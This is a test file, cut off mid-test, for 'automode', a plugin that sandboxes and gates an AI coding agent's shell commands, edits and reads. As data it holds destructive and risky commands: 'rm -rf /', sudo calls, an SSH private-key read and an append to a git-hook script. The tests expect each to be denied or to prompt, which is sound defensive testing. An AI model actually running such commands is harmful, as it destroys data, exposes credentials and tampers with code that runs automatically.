// The plugin itself (index.ts), driven through a stand-in for opencode's plugin context: the
// three hooks fire in opencode 2.2.7's order (tool.execute.before, shell.create.before,
// permission.evaluate). Run: npm test (test/run.mjs supplies a throwaway $HOME and XDG dirs).
import { execFileSync, spawn, spawnSync } from "node:child_process";
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import { after, afterEach, before, describe, mock, test } from "node:test";
import assert from "node:assert/strict";
import plugin from "../index.ts";
import { SessionState, takeMoment } from "../decide.ts";
// The session's moment is one per process, taken when decide.ts is loaded (round 4, B7-1). These
// tests make their files after that, so each SessionState here takes a moment of its own.
SessionState.moment = takeMoment;
import { pluginPath, walkCount } from "../sandbox.ts";
import { loadConfig } from "../config.ts";
import { KEV_SOCKET } from "../kev.ts";

const ROOT = path.resolve(import.meta.dirname, "..");
const home = os.homedir();
const configFile = path.join(process.env.XDG_CONFIG_HOME!, "opencode", "automode.json");
const stateDir = path.join(process.env.XDG_STATE_HOME!, "opencode-automode");
const lastDecision = () => JSON.parse(fs.readFileSync(path.join(stateDir, "decisions.jsonl"), "utf8").trim().split("\n").at(-1)!);
// A resume as the user makes it: the resume file's time is set just ahead of every pause made so
// far (a file system's clock can lag Date.now() by a tick), and the test waits until the clock has
// passed it, so that a pause made after the resume is never read as resumed already. (It was set
// seconds ahead before; on a fast machine a later pause fell within them.)
function touchResume(file: string): void {
  const at = Date.now() + 20;
  fs.utimesSync(file, new Date(at), new Date(at));
  while (Date.now() <= at + 1) {
    // wait out the clock
  }
}
const tmp = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "automode-plugin-")));
const project = path.join(tmp, "project");
// Lists reach lockwrite newline-separated.
const SEP = "\n";

assert.ok(configFile.startsWith(home) && !home.startsWith("/tmp"), "run through `npm test` (test/run.mjs), which supplies a throwaway $HOME");

type Hook = (event: any) => unknown;
interface Host {
  directory: string;
  tool: Hook;
  after: Hook;
  shell: Hook;
  permission: Hook;
  emit(event: unknown): Promise<void>;
  stop(): Promise<void>;
}
const hosts: Host[] = [];
// opencode's sessions and the one each was started from (a subagent's).
const sessionParents = new Map<string, string>();
const sessionForks = new Map<string, string>();

async function start(config?: unknown, options?: unknown, raw?: string | Buffer, directory = project, lookup?: Promise<void>): Promise<Host> {
  fs.mkdirSync(path.dirname(configFile), { recursive: true });
  if (raw !== undefined) fs.writeFileSync(configFile, raw);
  else if (config !== undefined) fs.writeFileSync(configFile, JSON.stringify(config));
  else fs.rmSync(configFile, { force: true });
  // opencode runs one instance of a plugin per location: a new one for a location replaces the
  // one before it, which is disposed of first (instances whose files overlap share one record of
  // what was written, council project review 10, round 29).
  for (const h of hosts.filter((h) => h.directory === directory)) {
    hosts.splice(hosts.indexOf(h), 1);
    await h.stop();
  }
  const hooks: Record<string, Hook> = {};
  const hook = (kind: string) => ({ hook: async (name: string, fn: Hook) => ((hooks[`${kind}.${name}`] = fn), { dispose: async () => {} }) });
  const queue: unknown[] = [];
  let wake: (() => void) | undefined;
  const ctx = {
    options,
    location: { directory },
    session: { get: async ({ sessionID }: { sessionID: string }) => {
      if (lookup) await lookup;
      return { id: sessionID, parentID: sessionParents.get(sessionID), ...(sessionForks.has(sessionID) ? { fork: { sessionID: sessionForks.get(sessionID) } } : {}) };
    } },
    tool: hook("tool"),
    shell: hook("shell"),
    permission: hook("permission"),
    event: {
      subscribe: ({ signal, types }: { signal: AbortSignal; types: string[] }) =>
        (async function* () {
          signal.addEventListener("abort", () => wake?.());
          while (!signal.aborted) {
            if (!queue.length) await new Promise<void>((r) => (wake = r));
            const event = queue.shift() as { type: string } | undefined;
            if (event && types.includes(event.type)) yield event;
          }
        })(),
    },
  };
  const dispose = await (plugin as any).setup(ctx);
  // With the plugin disabled opencode simply dispatches to no hooks.
  if (!Object.keys(hooks).length) {
    assert.equal(loadConfig(configFile, options).config.enabled, false);
    for (const name of ["tool.execute.before", "tool.execute.after", "shell.create.before", "permission.evaluate"]) hooks[name] = () => {};
  }
  const host: Host = {
    directory,
    tool: hooks["tool.execute.before"],
    after: hooks["tool.execute.after"],
    shell: hooks["shell.create.before"],
    permission: hooks["permission.evaluate"],
    // OpenCode 2.5.1 sends session.deleted without a location. Other events
    // default to this project unless a test explicitly supplies a location.
    async emit(event) {
      const stamp = event && typeof event === "object" && !("location" in event) && !("type" in event && event.type === "session.deleted");
      queue.push(stamp ? { location: { directory }, ...event } : event);
      wake?.();
      await new Promise((r) => setTimeout(r, 20));
    },
    stop: dispose,
  };
  hosts.push(host);
  return host;
}

let ids = 0;
// The shell's environment as opencode builds it: the session's, which is the plugin's own
// process's unless the session has another. So it carries the variables this process's git reads
// its configuration by (the runner's GIT_CONFIG_GLOBAL and GIT_CONFIG_NOSYSTEM): a shell without
// them would read other configuration than the checks did, and its git calls ask (eighth pass).
const GIT_OWN = Object.fromEntries(Object.entries(process.env).filter(([name]) => /^GIT_(CONFIG_GLOBAL|CONFIG_SYSTEM|CONFIG_NOSYSTEM|CEILING_DIRECTORIES|DISCOVERY_ACROSS_FILESYSTEM|NO_REPLACE_OBJECTS)$/.test(name))) as Record<string, string>;
const baseEnv = () => ({ PATH: process.env.PATH!, HOME: home, LANG: "C.UTF-8", TERM: "xterm-256color", OPENCODE_TERMINAL: "1", ...GIT_OWN });
// One shell tool call, as opencode makes it.
async function call(host: Host, command: string, o: { shell?: string; env?: Record<string, string | undefined>; noShell?: boolean; sessionID?: string; cwd?: string } = {}) {
  const id = `call-${++ids}`;
  const sessionID = o.sessionID ?? "s1";
  await host.tool({ tool: "shell", sessionID, messageID: "m1", id, input: { command } });
  const shell = { command, cwd: o.cwd ?? project, timeout: 120000, shell: o.shell ?? "/bin/bash", env: { ...baseEnv(), ...o.env } as Record<string, string | undefined> };
  if (!o.noShell) await host.shell(shell);
  const permission: any = { sessionID, action: "shell", resources: [command], source: { type: "tool", messageID: "m1", id }, effect: "allow" };
  await host.permission(permission);
  return { shell, permission, id };
}
const list = (env: Record<string, string | undefined>, name: string) => (env[name] ?? "").split(SEP).filter(Boolean);
const wrapped = (shell: { shell: string }) => shell.shell === path.join(ROOT, "sandbox", "bin", "bash");
// A shell left as it is, for its prompt: after a first line opencode always asks for (round 43).
const asWritten = (command: string) => `true automode\n${command}`;

before(() => {
  fs.mkdirSync(project);
  execFileSync("git", ["init", "-q", project]);
});
afterEach(async () => {
  for (const h of hosts.splice(0)) await h.stop();
  mock.timers.reset();
  // Tests that set up the plugin directly must not inherit another test's settings.
  fs.rmSync(configFile, { force: true });
  // B8-5: each test is a world of its own: no session of an earlier test was ever seen (the
  // plugin keeps, per session id, the moment the session was first seen at).
  fs.rmSync(path.join(stateDir, "moments"), { recursive: true, force: true });
  // Nor a resume file an earlier test put ahead of the clock (resume() dates it seconds ahead,
  // and on a fast machine the next test's pause falls within them and reads as resumed).
  fs.rmSync(path.join(stateDir, "resume"), { force: true });
});
after(() => fs.rmSync(tmp, { recursive: true, force: true }));

// Run before any enabled instance can create the state directory.
test("a disabled instance leaves state and Always allow replies alone", async () => {
  const snapshot = () => ["always.json", "decisions.jsonl"].map((file) => {
    const p = path.join(stateDir, file);
    return fs.existsSync(p) ? fs.statSync(p).size : undefined;
  });
  const existed = fs.existsSync(stateDir);
  const before = snapshot();
  const host = await start({ enabled: false });
  await host.emit({ type: "permission.asked", data: { id: "off", action: "shell", save: ["jq *"] } });
  await host.emit({ type: "permission.replied", data: { requestID: "off", reply: "always" } });
  assert.equal(fs.existsSync(stateDir), existed);
  assert.deepEqual(snapshot(), before);
});

describe("K1: one shell tool call", () => {
  test("r4 N1: disposing of the plugin closes the snapshots of its sessions", async () => {
    const host = await start({ useClassifier: false });
    const original = fs.openSync;
    const held: number[] = [];
    fs.openSync = ((p: any, flags: any, ...rest: any[]) => {
      const fd = (original as any)(p, flags, ...rest);
      if (typeof flags === "number" && flags & 0x200000) held.push(fd);
      return fd;
    }) as any;
    try {
      await call(host, "ls");
      assert.ok(held.length);
      await host.stop();
      for (const fd of held) assert.throws(() => fs.fstatSync(fd), /EBADF/);
    } finally {
      fs.openSync = original;
    }
  });
  const snapshots = () => fs.readdirSync("/proc/self/fd").filter((fd) => {
    try {
      return fs.readlinkSync("/proc/self/fd/" + fd) === path.join(project, ".git");
    } catch {
      return false;
    }
  }).length;
  test("session deletion closes idle snapshots and waits for live calls without losing project writes", async () => {
    const host = await start({ useClassifier: false });
    const pkg = path.join(project, "package.json");
    fs.writeFileSync(pkg, '{"name":"x","scripts":{"test":"echo ok"}}');
    const remove = (sessionID: string) => host.emit({ type: "session.deleted", data: { sessionID } });
    try {
      const initial = snapshots();
      const before = await call(host, "npm test", { sessionID: "idle" });
      assert.equal(before.permission.effect, "allow", before.permission.message);
      await host.after({ tool: "shell", sessionID: "idle", messageID: "m1", id: before.id, status: "completed" });
      assert.ok(snapshots() > initial);
      await remove("unknown");
      assert.ok(snapshots() > initial);
      await host.emit({ type: "session.deleted", location: { directory: home }, data: { sessionID: "idle" } });
      assert.ok(snapshots() > initial);
      await remove("idle");
      assert.equal(snapshots(), initial);
      const wrote = await call(host, "sed -i 's/echo ok/echo changed/' package.json", { sessionID: "busy" });
      assert.equal(wrote.permission.effect, "allow", wrote.permission.message);
      await host.emit({ type: "session.deleted", location: null, data: { sessionID: "busy" } });
      assert.ok(snapshots() > initial);
      await host.after({ tool: "shell", sessionID: "busy", messageID: "m1", id: wrote.id, status: "completed" });
      assert.equal(snapshots(), initial);
      const next = await call(host, "npm test", { sessionID: "next" });
      assert.equal(next.permission.effect, "ask");
      assert.match(next.permission.message, /package\.json/);
    } finally {
      fs.rmSync(pkg, { force: true });
    }
  });

  test("a shell that fails before permission evaluation releases its deleted session", async () => {
    const host = await start({ useClassifier: false });
    const initial = snapshots();
    const sessionID = "before-permission";
    const id = "early";
    await host.tool({ tool: "shell", sessionID, messageID: "m1", id, input: { command: "ls" } });
    const data = { sessionID, assistantMessageID: "m1", id };
    await host.emit({ type: "session.tool.failed", data: { ...data, sessionID: "other" } });
    await host.emit({ type: "session.deleted", data: { sessionID } });
    assert.ok(snapshots() > initial);
    await host.emit({ type: "session.tool.failed", data });
    assert.equal(snapshots(), initial);
  });

  for (const via of ["terminal event", "completion hook"]) {
    test(`session deletion releases a prompted shell after its ${via}`, async () => {
      const host = await start({ useClassifier: false });
      const sessionID = "prompted";
      const initial = snapshots();
      const { id, permission } = await call(host, "git init example", { sessionID });
      assert.equal(permission.effect, "ask");
      if (via === "terminal event") {
        await host.emit({ type: "permission.asked", data: { id: "request", action: "shell", source: permission.source } });
        await host.emit({ type: "permission.replied", data: { requestID: "request", reply: "once" } });
      }
      await host.emit({ type: "session.deleted", data: { sessionID } });
      assert.ok(snapshots() > initial);
      if (via === "terminal event") {
        await host.emit({ type: "session.tool.success", data: { sessionID, assistantMessageID: "m1", id } });
      } else {
        await host.after({ tool: "shell", sessionID, messageID: "m1", id, status: "completed" });
      }
      assert.equal(snapshots(), initial);
    });
  }

  test("session deletion preserves an approved edit without leaving a new snapshot open", async () => {
    const host = await start({ useClassifier: false });
    const initial = snapshots();
    const sessionID = "late-edit";
    const source = { type: "tool", messageID: "m1", id: "edit" };
    const pkg = path.join(project, "package.json");
    fs.writeFileSync(pkg, '{"name":"x","scripts":{"test":"echo ok"}}');
    try {
      const edit = { sessionID, source, action: "edit", resources: [".husky/change.sh", pkg], effect: "allow" };
      await host.permission(edit);
      assert.equal(edit.effect, "ask");
      // The hook can run before the subscriber sees the queued prompt and reply.
      await host.after({ tool: "edit", sessionID, messageID: source.messageID, id: source.id, status: "error" });
      await host.emit({ type: "permission.asked", data: { id: "edit", action: "edit", source } });
      await host.emit({ type: "session.tool.failed", data: { sessionID, assistantMessageID: "m1", id: "edit" } });
      await host.emit({ type: "session.deleted", data: { sessionID } });
      assert.equal(snapshots(), initial);
      await host.emit({ type: "permission.replied", data: { requestID: "edit", reply: "once" } });
      assert.equal(snapshots(), initial);
      const next = await call(host, "npm test", { sessionID: "after-edit" });
      assert.equal(next.permission.effect, "ask");
      assert.match(next.permission.message, /package\.json/);
    } finally {
      fs.rmSync(pkg, { force: true });
    }
  });

  test("session deletion during lookup still schedules retirement of an unstarted shell", async () => {
    const lookup = Promise.withResolvers<void>();
    const host = await start({ useClassifier: false }, undefined, undefined, project, lookup.promise);
    const initial = snapshots();
    const sessionID = "lookup";
    const tool = host.tool({ tool: "shell", sessionID, messageID: "m1", id: "lookup", input: { command: "ls" } });
    await host.emit({ type: "session.deleted", data: { sessionID } });
    mock.timers.enable({ apis: ["Date", "setTimeout"], now: Date.now() });
    lookup.resolve();
    await tool;
    assert.ok(snapshots() > initial);
    mock.timers.tick(61 * 60_000);
    assert.equal(snapshots(), initial);
  });

  for (const failOpen of [false, true]) test(`session deletion keeps a shell prompt after its idle timeout${failOpen ? " when reopening the snapshot fails" : ""}`, async () => {
    const host = await start({ useClassifier: false });
    const initial = snapshots();
    const sessionID = "expired";
    mock.timers.enable({ apis: ["Date"], now: Date.now() });
    const { id, permission } = await call(host, "git init example", { sessionID });
    assert.equal(permission.effect, "ask");
    await host.emit({ type: "permission.asked", data: { id: "late", sessionID, action: "shell", source: permission.source } });
    await host.emit({ type: "session.tool.failed", data: { sessionID, assistantMessageID: "m1", id } });
    mock.timers.tick(61 * 60_000);
    await host.emit({ type: "session.deleted", data: { sessionID } });
    assert.equal(snapshots(), initial);
    const open = fs.openSync;
    let failed = false;
    if (failOpen) fs.openSync = ((file: fs.PathLike, flags: fs.OpenMode, mode?: fs.Mode) => {
      if (!failed && typeof flags === "number" && (flags & 0x200000)) {
        failed = true;
        throw Object.assign(Error("simulated open failure"), { code: "EMFILE" });
      }
      return open(file, flags, mode);
    }) as typeof open;
    try {
      await host.emit({ type: "permission.replied", data: { requestID: "late", reply: "once" } });
    } finally {
      fs.openSync = open;
    }
    assert.equal(failed, failOpen);
    const other = await call(host, "ls", { sessionID: "other" });
    assert.match(other.permission.message, /may still be creating a repository/);
    await host.after({ tool: "shell", sessionID, messageID: "m1", id, status: "completed" });
    await host.after({ tool: "shell", sessionID: "other", messageID: "m1", id: other.id, status: "error" });
    await host.emit({ type: "session.deleted", data: { sessionID: "other" } });
    assert.equal(snapshots(), initial);
  });

  test("a new session inherits the newest pause across a resume", async () => {
    const host = await start({ useClassifier: false });
    for (const sessionID of ["first", "second"]) {
      const { id } = await call(host, "ls", { sessionID });
      await host.after({ tool: "shell", sessionID, messageID: "m1", id, status: "completed" });
    }
    const dir = path.join(project, "two-pauses");
    try {
      execFileSync("git", ["init", "-q", path.join(dir, "first")]);
      assert.match((await call(host, "ls", { sessionID: "first" })).permission.message, /paused/);
      const resume = path.join(stateDir, "resume");
      fs.writeFileSync(resume, "");
      touchResume(resume);
      execFileSync("git", ["init", "-q", path.join(dir, "second")]);
      assert.match((await call(host, "ls", { sessionID: "second" })).permission.message, /paused/);
      const next = await call(host, "ls", { sessionID: "third" });
      assert.equal(next.permission.effect, "ask");
      assert.match(next.permission.message, /two-pauses\/second/);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  test("session deletion preserves a pause even with an unpaused sibling", async () => {
    const host = await start({ useClassifier: false });
    for (const sessionID of ["sibling", "paused"]) {
      const { id } = await call(host, "ls", { sessionID });
      await host.after({ tool: "shell", sessionID, messageID: "m1", id, status: "completed" });
    }
    const dir = path.join(project, "pause-test");
    execFileSync("git", ["init", "-q", dir]);
    try {
      const sessionID = "paused";
      const { id, permission } = await call(host, "ls", { sessionID });
      assert.match(permission.message, /paused/);
      await host.after({ tool: "shell", sessionID, messageID: "m1", id, status: "error" });
      await host.emit({ type: "session.deleted", data: { sessionID } });
      const next = await call(host, "ls", { sessionID: "after-pause" });
      assert.equal(next.permission.effect, "ask");
      assert.match(next.permission.message, /paused/);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  test("an allowed command gets a sandboxed shell, and runs in it", async () => {
    const host = await start();
    const { shell, permission } = await call(host, "echo hello > out.txt && cat out.txt");
    assert.equal(permission.effect, "allow");
    assert.ok(wrapped(shell));
    assert.equal(shell.env.AUTOMODE_SHELL, "/bin/bash");
    assert.ok(list(shell.env, "AUTOMODE_RW").includes(project));
    assert.ok(list(shell.env, "AUTOMODE_RO").includes(path.join(project, ".git")));
    const r = spawnSync(shell.shell, ["-c", shell.command], { cwd: project, env: shell.env as NodeJS.ProcessEnv, encoding: "utf8" });
    assert.equal(r.stdout, "hello\n", r.stderr);
  });

  test("a command that asks keeps its shell, and the prompt says why", async () => {
    const host = await start();
    const { shell, permission } = await call(host, "sudo ls");
    assert.equal(permission.effect, "ask");
    assert.match(permission.message, /automode: .*root/);
    assert.equal(shell.shell, "/bin/bash");
    assert.equal(shell.env.AUTOMODE_SHELL, undefined);
  });

  test("a denied command is denied", async () => {
    const { permission, shell } = await call(await start(), "rm -rf /");
    assert.equal(permission.effect, "deny");
    assert.ok(!wrapped(shell));
  });

  test("allowed but not wrapped asks: no shell was created through the hook", async () => {
    const { permission } = await call(await start(), "ls", { noShell: true });
    assert.equal(permission.effect, "ask");
    assert.match(permission.message, /could not be sandboxed/);
  });

  test("allowed but not wrapped asks: a shell the wrapper does not stand in for", async () => {
    const { permission, shell } = await call(await start(), "ls", { shell: "/usr/bin/fish" });
    assert.equal(shell.shell, "/usr/bin/fish");
    assert.equal(permission.effect, "ask");
  });

  test("the sandbox switched off: an allow runs in the plain shell", async () => {
    const { permission, shell } = await call(await start({ sandbox: false }), "ls");
    assert.equal(permission.effect, "allow");
    assert.equal(shell.shell, "/bin/bash");
  });

  test("identical commands in flight are paired with their own shells in order", async () => {
    const host = await start();
    const command = "ls -la";
    const event = (id: string) => ({ tool: "shell", sessionID: "s1", messageID: "m1", id, input: { command } });
    await host.tool(event("a"));
    await host.tool(event("b"));
    const shells = [1, 2].map(() => ({ command, cwd: project, timeout: 1, shell: "/bin/bash", env: baseEnv() as Record<string, string | undefined> }));
    for (const s of shells) await host.shell(s);
    assert.ok(shells.every(wrapped));
    for (const id of ["a", "b"]) {
      const permission: any = { sessionID: "s1", action: "shell", resources: [command], source: { type: "tool", messageID: "m1", id }, effect: "allow" };
      await host.permission(permission);
      assert.equal(permission.effect, "allow", id);
    }
  });

  test("H7: a call whose shell never came does not take the next identical command's sandbox", async () => {
    mock.timers.enable({ apis: ["Date"], now: Date.now() });
    const host = await start();
    await call(host, "ls -l", { noShell: true }); // orphaned: opencode never created its shell
    mock.timers.tick(60_000);
    const { permission, shell } = await call(host, "ls -l");
    assert.ok(wrapped(shell));
    assert.equal(permission.effect, "allow", permission.message);
  });

  test("the decision log measures elapsed time across wall clock changes", async (t) => {
    const host = await start({ classifier: { endpoint: "http://localhost" } });
    let now = Date.now();
    t.mock.method(Date, "now", () => now);
    t.mock.method(globalThis, "fetch", async () => {
      now -= 60_000;
      return Response.json({ answers: { risky: { noul: 0.9 } } });
    });
    await call(host, "frobnicate --all");
    const entry = lastDecision();
    assert.equal(entry.by, "model");
    assert.ok(entry.ms >= 0, JSON.stringify(entry));
    assert.ok(entry.totalMs >= entry.ms, JSON.stringify(entry));
  });
  test("model errors ask", async () => {
    const host = await start({ classifier: { endpoint: "http://127.0.0.1:9", timeoutMs: 500 } });
    const { permission } = await call(host, "frobnicate --all");
    assert.equal(permission.effect, "ask");
    assert.match(permission.message, /model gave no answer/);
  });

  test("the classifier switched off: what the rules leave open asks", async () => {
    const { permission } = await call(await start({ useClassifier: false }), "frobnicate --all");
    assert.equal(permission.effect, "ask");
    assert.match(permission.message, /model, which is off/);
  });
  test("invalid settings skip the default classifier and explain the prompt", async (t) => {
    fs.mkdirSync(path.dirname(KEV_SOCKET), { recursive: true });
    let requests = 0;
    const server = http.createServer((_req, res) => {
      requests++;
      res.end(JSON.stringify({ answers: { risky: { noul: 0.1 } } }));
    });
    await new Promise<void>((resolve, reject) => server.once("error", reject).listen(KEV_SOCKET, resolve));
    t.after(async () => {
      const closed = new Promise<void>((resolve) => server.close(() => resolve()));
      server.closeAllConnections();
      await closed;
      assert.ok(!fs.existsSync(KEV_SOCKET));
    });
    const { permission } = await call(await start({ badSetting: true }), "frobnicate --all");
    assert.equal(requests, 0);
    assert.equal(permission.effect, "ask");
    assert.match(permission.message, /settings are invalid.*badSetting/);
    await call(await start(), "frobnicate --all");
    assert.equal(requests, 1);
  });

  test("a hook that throws asks instead of allowing", async () => {
    const host = await start();
    const permission: any = { sessionID: "s1", action: "edit", resources: [null], effect: "allow" };
    await host.permission(permission);
    assert.equal(permission.effect, "ask");
  });
});

describe("K1: edit and read only tighten", () => {
  for (const hidden of [".aws", ".ssh", ".gnupg"]) test(`r4 8: edit protects a bare repository two levels below ${hidden}`, async () => {
    const base = path.join(project, hidden);
    const bare = path.join(base, "fixtures", "fixture.git");
    execFileSync("git", ["init", "-q", "--bare", bare]);
    try {
      const host = await start({ useClassifier: false });
      const permission: any = { sessionID: "s1", action: "edit", resources: [path.join(bare, "hooks", "pre-receive")], effect: "allow" };
      await host.permission(permission);
      assert.equal(permission.effect, "ask");
      // For the repository's sake, not for the credential directory's.
      assert.match(permission.message, /edit changes .*fixture\.git\/hooks, which git or opencode runs or loads/);
    } finally { fs.rmSync(base, { recursive: true, force: true }); }
  });
  const evaluate = async (action: string, resource: string, effect = "allow") => {
    const permission: any = { sessionID: "s1", action, resources: [resource], effect };
    await (await start()).permission(permission);
    return permission.effect;
  };
  test("an edit inside the project is left alone", async () => assert.equal(await evaluate("edit", "src/a.ts"), "allow"));
  test("an edit never turns opencode's ask into an allow", async () => assert.equal(await evaluate("edit", "src/a.ts", "ask"), "ask"));
  test("an edit outside the project asks", async () => assert.equal(await evaluate("edit", path.join(home, "notes.txt")), "ask"));
  test("J2: an edit of .git/config or a hook asks", async () => {
    assert.equal(await evaluate("edit", ".git/config"), "ask");
    assert.equal(await evaluate("edit", ".git/hooks/pre-commit"), "ask");
  });
  test("r4 21 (tenth pass): a hook linked to a script of the project: a call is allowed and cannot rewrite the script, and an edit of the script asks", async () => {
    const script = path.join(project, "scripts", "pre-commit");
    const hook = path.join(project, ".git", "hooks", "pre-commit");
    fs.mkdirSync(path.dirname(script), { recursive: true });
    fs.writeFileSync(script, "#!/bin/sh\nexit 0\n", { mode: 0o755 });
    fs.symlinkSync("../../scripts/pre-commit", hook);
    try {
      const { shell, permission } = await call(await start(), "echo planted >> scripts/pre-commit");
      assert.equal(permission.effect, "allow", permission.message);
      assert.ok(wrapped(shell));
      assert.ok(list(shell.env, "AUTOMODE_RO").includes(script));
      const r = spawnSync(shell.shell, ["-c", shell.command], { cwd: project, env: shell.env as NodeJS.ProcessEnv, encoding: "utf8" });
      assert.notEqual(r.status, 0);
      assert.equal(fs.readFileSync(script, "utf8"), "#!/bin/sh\nexit 0\n");
      const permitted: any = { sessionID: "s1", action: "edit", resources: ["scripts/pre-commit"], effect: "allow" };
      await (await start()).permission(permitted);
      assert.equal(permitted.effect, "ask");
      assert.match(permitted.message, /edit changes .*scripts\/pre-commit, which git or opencode runs or loads/);
      assert.equal(await evaluate("edit", "src/a.ts"), "allow");
    } finally {
      fs.rmSync(hook);
      fs.rmSync(path.join(project, "scripts"), { recursive: true, force: true });
    }
  });
  test("r4 21 (eleventh pass): a checkout that would rewrite a linked hook's script asks, naming it; one that leaves it as it is, and a status, are allowed", async () => {
    const script = path.join(project, "scripts", "pre-commit");
    const hook = path.join(project, ".git", "hooks", "pre-commit");
    const git = (...args: string[]) => execFileSync("git", ["-C", project, ...args], { encoding: "utf8", stdio: ["ignore", "pipe", "pipe"] });
    fs.mkdirSync(path.dirname(script), { recursive: true });
    fs.writeFileSync(script, "#!/bin/sh\nexit 0\n", { mode: 0o755 });
    try {
      git("add", "scripts/pre-commit");
      git("commit", "-qm", "one");
      git("branch", "same");
      git("checkout", "-q", "-b", "other");
      fs.writeFileSync(script, "#!/bin/sh\necho other >/dev/null\nexit 0\n");
      git("commit", "-qam", "other");
      git("checkout", "-q", "-");
      fs.symlinkSync("../../scripts/pre-commit", hook);
      const host = await start();
      const other = await call(host, "git checkout other");
      assert.equal(other.permission.effect, "ask");
      assert.match(other.permission.message, /git checkout would rewrite .*scripts\/pre-commit, which the sandbox keeps read-only/);
      for (const command of ["git switch same", "git status"]) assert.equal((await call(host, command)).permission.effect, "allow", command);
    } finally {
      fs.rmSync(hook, { force: true });
      fs.rmSync(path.join(project, "scripts"), { recursive: true, force: true });
      // The project as the other tests have it: a repository with no commit.
      fs.rmSync(path.join(project, ".git"), { recursive: true, force: true });
      execFileSync("git", ["init", "-q", project]);
    }
  });
  test("r4 21 (twelfth pass): a merge after a fetch in the same call asks, saying why; the merge alone is allowed; a pull that asks says how to have it told", async () => {
    const agents = path.join(project, "AGENTS.md");
    const origin = `${project}-origin.git`;
    const git = (...args: string[]) => execFileSync("git", ["-C", project, ...args], { encoding: "utf8", stdio: ["ignore", "pipe", "pipe"] });
    fs.writeFileSync(agents, "# one\n");
    try {
      git("add", "AGENTS.md");
      git("commit", "-qm", "one");
      execFileSync("git", ["clone", "-q", "--bare", project, origin]);
      git("remote", "add", "origin", origin);
      git("fetch", "-q", "origin");
      git("branch", "-q", `--set-upstream-to=origin/${git("branch", "--show-current").trim()}`);
      // (Each in a session of its own: after an ask, the next git command is the model's.)
      const chained = await call(await start(), "git fetch && git merge --ff-only @{upstream}", { sessionID: "r4-12-chained" });
      assert.equal(chained.permission.effect, "ask");
      assert.match(chained.permission.message, /git merge may rewrite .*AGENTS\.md, which the sandbox keeps read-only.*git fetch in the same command/);
      const alone = await call(await start(), "git merge --ff-only @{upstream}", { sessionID: "r4-12-alone" });
      assert.equal(alone.permission.effect, "allow", alone.permission.message);
      const pulled = await call(await start(), "git pull", { sessionID: "r4-12-pulled" });
      assert.equal(pulled.permission.effect, "ask");
      assert.match(pulled.permission.message, /run `git fetch` first, then `git merge --ff-only @\{upstream\}` or `git rebase @\{upstream\}`, which can be told/);
    } finally {
      fs.rmSync(agents, { force: true });
      fs.rmSync(origin, { recursive: true, force: true });
      // The project as the other tests have it: a repository with no commit.
      fs.rmSync(path.join(project, ".git"), { recursive: true, force: true });
      execFileSync("git", ["init", "-q", project]);
    }
  });
  test("J2: an edit of the project's opencode config asks", async () => {
    assert.equal(await evaluate("edit", "opencode.json"), "ask");
    assert.equal(await evaluate("edit", ".opencode/plugin/x.ts"), "ask");
  });
  test("a read of a credential file asks", async () => assert.equal(await evaluate("read", path.join(home, ".ssh", "id_ed25519")), "ask"));
  test("an ordinary read is left alone", async () => assert.equal(await evaluate("read", "README.md"), "allow"));
});

describe("H5: scheduled checks and shell permissions without a tool call", () => {
  test("a non-Error failure while reading a request still prompts and logs the reason", async () => {
    const host = await start({ useClassifier: false });
    const event = { sessionID: "s1", action: "shell", resources: ["ls"], effect: "allow", message: "", get metadata() { throw null; } };
    await host.permission(event);
    assert.equal(event.effect, "ask");
    assert.match(event.message, /automode failed, asking instead: unknown error/);
    assert.equal(lastDecision().reason, event.message);
  });
  const unattended = (run: string) => ({ sessionID: "s1", action: "shell", resources: [run], metadata: { schedule: "nightly", mode: "if", unattended: true, run }, effect: "allow" }) as any;
  test("scheduled and unseen commands stay clipped in the log", async () => {
    const host = await start();
    const run = "echo " + "x".repeat(4_000) + " tail-marker";
    for (const event of [unattended(run), { sessionID: "s1", action: "shell", resources: [run], effect: "allow" }]) {
      await host.permission(event);
      const entry = lastDecision();
      assert.equal(entry[event.metadata ? "schedule" : "unseen"], true);
      assert.equal(entry.command, run.slice(0, 4_000) + ` ... (${run.length} chars)`);
      assert.doesNotMatch(JSON.stringify(entry), /tail-marker/);
    }
  });
  test("a schedule's approval is judged whoever created the schedule, and at most asks", async () => {
    const host = await start();
    const harmless = unattended("ls");
    await host.permission(harmless);
    assert.equal(harmless.effect, "ask");
    assert.match(harmless.message, /scheduled check runs unsandboxed/);
    const risky = unattended("sudo systemctl restart nginx");
    await host.permission(risky);
    assert.equal(risky.effect, "ask");
    const wipe = unattended("rm -rf /");
    await host.permission(wipe);
    assert.equal(wipe.effect, "deny");
  });
  test("a later run of a check (no tool call, no metadata) cannot be sandboxed, so it never becomes an allow by rule", async () => {
    const host = await start();
    const tick: any = { sessionID: "s1", action: "shell", resources: ["ls"], effect: "ask" };
    await host.permission(tick);
    assert.equal(tick.effect, "ask");
  });
});

describe("K1: the Always-allow mirror", () => {
  test("plain patterns on the allowlist are saved per project, others are ignored", async () => {
    const host = await start();
    assert.equal((await call(host, "wc -l README")).permission.effect, "allow");
    const alwaysFile = path.join(stateDir, "always.json");
    await host.emit({ type: "permission.asked", data: { id: "per_1", action: "shell", save: ["tsc *", "curl *", "re:.*"] } });
    await host.emit({ type: "permission.replied", data: { requestID: "per_1", reply: "always" } });
    const saved = JSON.parse(fs.readFileSync(alwaysFile, "utf8"));
    assert.deepEqual(saved[project], ["tsc *"]);
    assert.equal(fs.statSync(alwaysFile).mode & 0o777, 0o600);
  });
  test("review 10: a reply given in another project, or in none, is not saved for this one", async () => {
    // (Round 28, Sol: opencode 2.5.1 hands a plugin's event subscription every location's
    // events, so an instance for one project saw another's "Always allow".)
    const host = await start();
    const alwaysFile = path.join(stateDir, "always.json");
    const savedHere = () => (fs.existsSync(alwaysFile) ? (JSON.parse(fs.readFileSync(alwaysFile, "utf8"))[project] ?? []) : []);
    const elsewhere = path.join(tmp, "r28-other-project");
    for (const [n, location] of [["a", { directory: elsewhere }], ["b", undefined]] as const) {
      await host.emit({ type: "permission.asked", location, data: { id: `per_r28${n}`, sessionID: "r28", action: "shell", save: ["jq *"] } });
      await host.emit({ type: "permission.replied", location, data: { sessionID: "r28", requestID: `per_r28${n}`, reply: "always" } });
      assert.ok(!savedHere().includes("jq *"), String(location?.directory));
    }
